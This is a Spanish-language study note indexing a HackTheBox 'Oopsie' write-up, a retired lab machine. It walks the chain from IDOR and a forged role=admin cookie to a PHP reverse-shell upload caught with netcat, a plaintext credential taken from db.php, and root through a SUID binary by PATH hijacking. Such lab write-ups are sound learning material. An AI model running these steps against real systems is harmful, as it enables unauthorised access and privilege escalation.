---
tipo: fuente
autor: "HackTheBox"
url: "https://app.hackthebox.com/starting-point"
formato: máquina
leido: 
aliases:
  - HTB Oopsie
  - Oopsie
tags:
  - dominio/web
  - plataforma/linux
---

# @htb-oopsie

## De qué va

Máquina **Oopsie** de HackTheBox (Linux, Starting Point, dificultad Fácil, retirada). Control de acceso roto encadenado: **IDOR** + **manipulación de cookie de rol** llegan al panel admin, de ahí **file upload** a webshell, y el privesc es un binario **SUID** con **PATH hijacking**.

Esto es la **nota índice del writeup** (literatura). El criterio de cada técnica vive en su nota; acá queda la cadena concreta. Datos de un box retirado = públicos, no caducan. Objetivo = `10.129.X.X`; atacante = `10.10.14.x`.

## Cadena en una línea

`nmap` (22/80) → comentario HTML revela `/cdn-cgi/login/` → login como guest → **IDOR** (`id=1` = admin) + **cookie `role=admin`** → sección de upload → **webshell PHP** (ubicación por `gobuster` → `/uploads/`) → shell `www-data` → cred en `db.php` → `su robert` → binario **SUID** `bugtracker` llama `cat` sin ruta → **PATH hijacking** → root.

## Reconocimiento

> **Técnica:** [[MOC - Reconocimiento de red]] · [[MOC - Reconocimiento web]]
>
> 1. `nmap -p- -sS` + `-sCV` → **22** (SSH) y **80** (Apache).
> 2. El sitio es estático; el **código fuente** tiene un comentario con `/cdn-cgi/login/` → panel de login con opción de entrar como **guest**.

^recon

## Acceso roto — IDOR + cookie de rol

> **Técnica:** [[Control de acceso - IDOR]] · [[MOC - Broken access control]]
>
> 1. Como guest, la URL trae `id=2`. Cambio a `id=1` → **IDOR**: veo los datos del usuario admin (y su `access ID`).
> 2. La cookie `role=guest`. La cambio a `role=admin` → se habilita la sección de **upload de archivos**.
> 3. **Confirma:** acceso a funcionalidad admin sin ser admin — dos fallos de autorización encadenados.

^bac

## Foothold — file upload → webshell

> **Técnica:** [[MOC - File upload]] · [[MOC - Shells]]
>
> 1. El server corre PHP y el upload no filtra → subo `php-reverse-shell.php`.
> 2. `gobuster dir -x php` encuentra `/uploads/`; visito `/uploads/php-reverse-shell.php` con listener `nc -lvnp 4444`.
> 3. Estabilizo (`python3 -c 'import pty; pty.spawn("/bin/bash")'`).
> 4. Lateral a `robert`: `grep -Ri password /var/www/html/` → `db.php` con `robert:M3g4C0rpUs3r!` → `su robert`.
> 5. **Confirma:** shell como `robert`; `user.txt`.

^upload

## Privesc — SUID + PATH hijacking

> **Técnica:** [[Enumeración de privesc Linux - matriz de referencia]] (SUID + PATH hijacking) · [[MOC - Post-explotación]]
>
> 1. `robert ∈ grupo bugtracker`. `find / -perm -4000 -group bugtracker 2>/dev/null` → `/usr/bin/bugtracker` (**SUID root**).
> 2. El binario llama a **`cat` sin ruta absoluta** → PATH hijacking: creo `/tmp/cat` (`#!/bin/bash\n/bin/bash`), `chmod +x`, `export PATH=/tmp:$PATH`.
> 3. Corro `/usr/bin/bugtracker` → ejecuta mi `cat` con privilegios de root.
> 4. **Confirma:** shell root; `root.txt`.

^suid

## Qué me llevo

- [ ] Técnicas que alimenta este box → [[Control de acceso - IDOR]] · [[MOC - File upload]] · [[Enumeración de privesc Linux - matriz de referencia]] (`probado:` → fecha real **solo si lo corrí**, `contexto: htb-oopsie`)
- [ ] Nada nuevo: todas las técnicas ya tienen nota. Buen caso de validación para IDOR, file upload y PATH hijacking a la vez.

## Notas

Writeup índice, no monolito (anti-patrón en [[Estructura del vault]]). Oopsie encadena **dos fallos de autorización** (IDOR + cookie de rol) antes de tocar el upload, y cierra con el PATH hijacking más canónico del privesc Linux. Datos del box son de un retirado público: no es dato de cliente.
